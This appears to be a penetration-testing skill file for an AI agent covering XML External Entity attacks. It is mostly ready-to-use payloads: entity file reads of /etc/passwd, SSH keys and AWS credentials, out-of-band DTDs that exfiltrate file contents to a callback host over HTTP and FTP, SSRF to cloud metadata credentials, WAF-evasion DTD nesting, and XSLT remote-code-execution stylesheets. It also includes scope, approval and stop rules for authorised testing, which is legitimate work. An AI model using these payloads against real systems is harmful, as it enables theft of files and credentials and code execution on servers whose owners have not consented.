---
id: xxe
name: XML External Entity
description: "XML parser entity resolution, file read, OOB exfiltration, SSRF chains, SVG/OOXML/SOAP/SAML contexts and error-based blind XXE."
aliases: [xxe, xml-external-entity]
triggers: [xxe, xml external entity, xml, svg, doctype, ooxml, saml, soap, xinclude, oob xxe]
route: xxe
---

# XML External Entity

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Tool watchdog applies: any parser fuzzer / DTD fetch loop > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at the first proof of file read or internal reachability. -->
<!-- expect:// RCE, XSLT RCE, Solr RCE, billion-laughs: hypothesis only until explicit approval + non-prod. -->

## When to use

The application parses XML in any form: SOAP, REST `application/xml`, SVG, OOXML
(`.docx`, `.xlsx`, `.pptx`), SAML, RSS/Atom, XHTML, GPX, XMPP, XSLT, or an
XInclude-enabled processor.

Also use when:

- A JSON endpoint accepts `Content-Type: application/xml` (dual-format parsers).
- A file upload accepts `.svg`, `.docx`, `.xlsx`, `.pptx`, or XML config.
- A SOAP endpoint exists (WSDL, `SOAPAction`).
- A SAML `SAMLResponse` is base64-decoded and parsed server-side.
- A PDF/HTML renderer processes SVG/XML included in the HTML.

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- A unique Collaborator/Interactsh domain recorded in `notes/session-bootstrap.md`.
- A known-benign local file to read (`/etc/hostname` on Linux, or a file you control).
- A stable baseline request/response (raw, timestamped).
- Stop condition written: first proof of file read or internal reachability, then stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout, `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason, evidence path.

Applies to parser fuzzers, OOXML rebuilder loops, `gopherus`, batch DTD fetchers.

## Phase 0 — Attack surface discovery

### Direct XML inputs

- [ ] SOAP endpoints (`text/xml`, `application/soap+xml`, WSDL)
- [ ] REST APIs accepting `application/xml`
- [ ] File upload: `.xlsx`, `.docx`, `.pptx`, `.svg`, `.gpx`, `.xml`
- [ ] RSS/Atom feed parsers
- [ ] XML config import
- [ ] SAML `SAMLResponse` (base64-decoded XML)
- [ ] XHTML documents (strict XHTML is valid XML)
- [ ] XMPP protocol messages

### Non-obvious XML processing

- [ ] Change `Content-Type: application/json` → `application/xml` on a JSON POST; rewrite body as XML. Many backends use dual-format parsers or auto-detect.
- [ ] PDF generators (wkhtmltopdf, PrinceXML) that embed SVG/XML in HTML.
- [ ] XInclude-enabled processors (Apache Cocoon, Xerces-J, libxml2 with XInclude).
- [ ] XSLT pipelines (`<?xml-stylesheet?>` reference).

## Phase 1 — First-pass confirmation (bounded)

Step 1 — internal entity expansion:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe "test">]>
<root><data>&xxe;</data></root>
```

If `test` reflects → entity expansion works; proceed to file read.

Step 2 — classic file read:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```

Step 3 — benign file first (safer):

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
```

Step 4 — if no reflection → OOB test via Collaborator:

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://<collab>/">]>
<root>&xxe;</root>
```

DNS/HTTP hit confirms XXE even when the body is not reflected.

Step 5 — DOCTYPE-based SSRF (no entity reflection needed):

```xml
<!DOCTYPE foo PUBLIC "-//attacker//DTD//EN" "http://<collab>/notify">
<root>normal content</root>
```

## Phase 2 — File read targets

### Linux

```text
/etc/passwd
/etc/shadow           (requires root)
/etc/hosts
/proc/self/environ    (env vars: DB creds, API keys)
/proc/self/cmdline    (process command line)
/var/log/apache2/access.log   (may contain passwords in URLs)
/home/USER/.ssh/id_rsa
/home/USER/.aws/credentials
/home/USER/.bash_history
```

### Windows

```text
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\xampp\htdocs\wp-config.php
C:\Users\Administrator\.ssh\id_rsa
```

Read only the first record needed to prove access. Redact before sharing.

## Phase 3 — OOB exfiltration (critical when direct read is blind)

Step 1 — attacker-hosted DTD. Host at `http://<collab>/evil.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % exfil "<!ENTITY exfiltrate SYSTEM 'http://<collab>/?data=%file;'>">
%exfil;
```

Payload sent to target:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://<collab>/evil.dtd">
  %dtd;
]>
<root>&exfiltrate;</root>
```

File contents appear in the Collaborator HTTP log.

Step 2 — error-based OOB (when HTTP is blocked). `http://<collab>/error.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

The parser error includes the file content.

Step 3 — FTP-based exfil (multi-line files):

```text
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % exfil "<!ENTITY &#x25; send SYSTEM 'ftp://<collab>:2121/%file;'>">
%exfil;
%send;
```

Each line of the file arrives as a separate FTP command. Use only with the
user-provided Collaborator; never self-trigger.

Step 4 — base64 to survive newlines:

```xml
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
```

Decode the base64 in the response.

## Phase 4 — Context-specific payloads

### SVG upload

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="100">
  <text font-size="16">&xxe;</text>
</svg>
```

Upload as `.svg` → view `/uploads/file.svg` → file content rendered as text.

### OOXML (docx/xlsx/pptx)

```bash
# 1. Extract
unzip original.docx -d extracted/

# 2. Inject DOCTYPE into word/document.xml (after XML declaration):
#    <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
#    Replace a text element with &xxe;

# 3. Also try [Content_Types].xml and xl/sharedStrings.xml (xlsx)

# 4. Repackage
cd extracted && zip -r ../malicious.docx .
```

The server-side parser (Apache POI, python-docx, OpenXML SDK) processes entities
during import → OOB exfil triggers even if the file is not rendered.

### SOAP endpoint

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <getUser>
      <id>&xxe;</id>
    </getUser>
  </soap:Body>
</soap:Envelope>
```

Also test the SOAPAction header and WSDL import endpoints.

### SAML

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <saml:Assertion>
    <saml:Subject>
      <saml:NameID>&xxe;</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

Re-encode to base64, submit as SAMLResponse parameter.

### RSS/Atom

Inject into feed items if user content is included in the feed body.

### GPX

Upload `.gpx` file; test if parsed server-side.

### XHTML

Strict XHTML is valid XML; DOCTYPE injection applies.

## Phase 5 — XInclude (when DOCTYPE is blocked)

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text"/>
</foo>
```

Works in Apache Cocoon, Xerces-J, libxml2 with XInclude support enabled.

## Phase 6 — Protocol handlers

```xml
<!-- HTTP (SSRF) -->
<!ENTITY xxe SYSTEM "http://internal.company.com/admin/">

<!-- File read -->
<!ENTITY xxe SYSTEM "file:///etc/passwd">

<!-- PHP wrapper (PHP + libxml2) -->
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">

<!-- FTP (exfil / port scan) -->
<!ENTITY xxe SYSTEM "ftp://<collab>:21/x">

<!-- Gopher (Redis, SMTP) — non-prod only -->
<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/info%0d%0a">
```

## Phase 7 — XXE → SSRF chain

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root>&xxe;</root>
```

Combines XXE file read + SSRF into one payload. Stop at reachability; do not read
credentials.

## Phase 8 — Defense bypass

- [ ] Parser blocks DOCTYPE → try XInclude (Phase 5).
- [ ] Schema validation → inject comments or CDATA after schema validation but before entity processing.
- [ ] Binary response → `php://filter/convert.base64-encode`.
- [ ] Network restrictions on OOB → DNS-only OOB: `SYSTEM "file://HASH.<collab>/"` (DNS lookup leaks data).
- [ ] External DTD blocked but local DTD exists → local DTD injection (Phase 9).
- [ ] Shallow WAF → parameter entity chaining (Phase 10).

## Phase 9 — Local DTD injection (blind amplification)

When external entities are blocked but local DTD files exist on the server:

```xml
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
```

### Common local DTD paths

#### Linux

```text
/usr/share/yelp/dtd/docbookx.dtd
/usr/share/xml/fontconfig/fonts.dtd
/usr/share/sgml/docbook/xml-dtd-*/docbookx.dtd
/usr/share/xml/scrollkeeper/dtds/scrollkeeper-omf.dtd
/opt/IBM/WebSphere/AppServer/properties/sip-app_1_0.dtd
/usr/share/struts/struts-config_1_0.dtd
/usr/share/nmap/nmap.dtd
/opt/zaproxy/xml/alert.dtd
```

#### Windows

```text
C:\Windows\System32\wbem\xml\cim20.dtd
C:\Windows\System32\wbem\xml\wmi20.dtd
C:\Program Files\IBM\WebSphere\*.dtd
C:\Program Files (x86)\Lotus\*.dtd
```

#### Inside JAR files (Java apps)

```text
jar:file:///usr/share/java/tomcat-*.jar!/javax/servlet/resources/web-app_2_3.dtd
jar:file:///opt/wildfly/modules/*.jar!/org/jboss/as/*.dtd
file:///usr/share/java/struts2-core-*.jar!/struts-2.5.dtd
```

### Why it works

- External connections blocked (firewall/WAF/egress filter).
- `file://` to local files usually allowed.
- Local DTD is trusted → entity overrides inject attacker-controlled definitions.

## Phase 10 — DTD nesting tricks

### Parameter entity within parameter entity

```xml
<!DOCTYPE foo [
  <!ENTITY % a "&#x25; b;">
  <!ENTITY % b SYSTEM "http://<collab>/chain.dtd">
  %a;
]>
```

The parser expands `%a;` → `%b;` → fetches external DTD. Some WAFs only inspect
the first level of entity definitions.

### Triple-nested for filter evasion

```text
<!-- <collab>/stage1.dtd -->
<!ENTITY % s2 SYSTEM "http://<collab>/stage2.dtd">
%s2;

<!-- <collab>/stage2.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % s3 "<!ENTITY &#x25; exfil SYSTEM 'http://<collab>/?d=%file;'>">
%s3;
%exfil;
```

Payload sent to target only references `stage1.dtd` — the file read happens two
DTD fetches deep, evading shallow WAF inspection.

## Phase 11 — Error-based XXE

### Method 1 — non-existent file reference

`<collab>/error.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

### Method 2 — XML schema validation error

```xml
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'jar:file:///nonexistent!/%file;'>">
  %eval;
  %err;
]>
```

`jar:` handler generates verbose errors with the entity value.

### Method 3 — integer overflow / type error

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % int "<!ENTITY &#x25; trick SYSTEM 'file:///%file;'>">
%int;
%trick;
```

## Phase 12 — XSLT and XXE

### XSLT file read

```xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:value-of select="document('file:///etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```

### XSLT RCE (approval required, non-prod only)

```xml
<!-- Xalan-J -->
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime">
  <xsl:template match="/">
    <xsl:variable name="rtObj" select="rt:getRuntime()"/>
    <xsl:variable name="process" select="rt:exec($rtObj,'id')"/>
  </xsl:template>
</xsl:stylesheet>

<!-- PHP libxslt with registerPHPFunctions -->
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:php="http://php.net/xsl">
  <xsl:template match="/">
    <xsl:value-of select="php:function('system','id')"/>
  </xsl:template>
</xsl:stylesheet>
```

### XXE → XSLT chain

If the target accepts `<?xml-stylesheet?>` reference, inject both an external
entity and a malicious XSLT to escalate from file read to RCE (non-prod only).

## Phase 13 — Known CVE patterns (hypothesis, approval required)

- [ ] Apache Solr CVE-2017-12629: XXE + VelocityResponseWriter RCE. Non-prod only.
- [ ] PHP `expect://`: `<!ENTITY xxe SYSTEM "expect://id">` — only if expect extension loaded. Non-prod only.
- [ ] Office preview pipelines: POI, python-docx, OpenXML SDK parse entities during import.
- [ ] PDF generators: wkhtmltopdf, PrinceXML process SVG/XML in HTML.

## High-value signals

- `/etc/passwd`, `/etc/hostname`, or app config readable in the response.
- Cloud metadata or internal service reachable via external entity.
- SAML assertion parsing accepts attacker-controlled entities.
- OOXML import triggers OOB callback even without rendering.
- Error-based XXE leaks file content in the parser error.
- Local DTD injection works when external DTD is blocked.

## Evidence

- Exact XML payload and the response containing the resolved entity.
- Parser/version fingerprint (error text, headers, stack traces).
- Redacted file content proving read access (marker + first 6 chars).
- OOB: Collaborator log excerpt (marker, timestamp, source IP).
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- Parser rejects DOCTYPE and returns a clean validation error (no entity expansion).
- Entity is expanded but no external resolution occurs.
- Input is parsed as JSON despite the XML content type (no XML parser reached).
- OOB callback caused by the browser, not the server (check source IP + UA).
- Shared Collaborator hit from an unrelated scan (no unique token correlation).
- Billion-laughs payload causes a timeout but no data exposure (DoS, not XXE read).
- File read returns an error page but no content (path blocked).

## Learning engine hooks (optional, recommended)

- `during_testing` signals: `entity_expansion`, `file_read_confirmed`,
  `oob_callback_xxe`, `error_based_leak`, `xinclude_works`,
  `local_dtd_injection`, `ooxml_import_oob`.
- `after_finding` severity calibrated by `prioritization.md`; non-confirmed capped at P2.

## Promotion & FP gate

- Never promote past `OBSERVATION` without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` (Ten-question FP gate) before any report.
- Stop at the first proof of file read or internal reachability.
- No billion-laughs / DoS: report only if the program explicitly allows DoS testing.
- `expect://` RCE, XSLT RCE, Solr RCE: explicit approval + non-prod only.
- OOB uses only the user-provided Collaborator/Interactsh domain.

## Reporting

State the parser, the enabled feature (DTD / external entities / XInclude),
the file or network boundary reached, and the exact payload. Include the raw
request/response and the redacted file content. Recommend disabling DTDs and
external entities, hardening the parser, blocking `expect://`, and egress
controls.
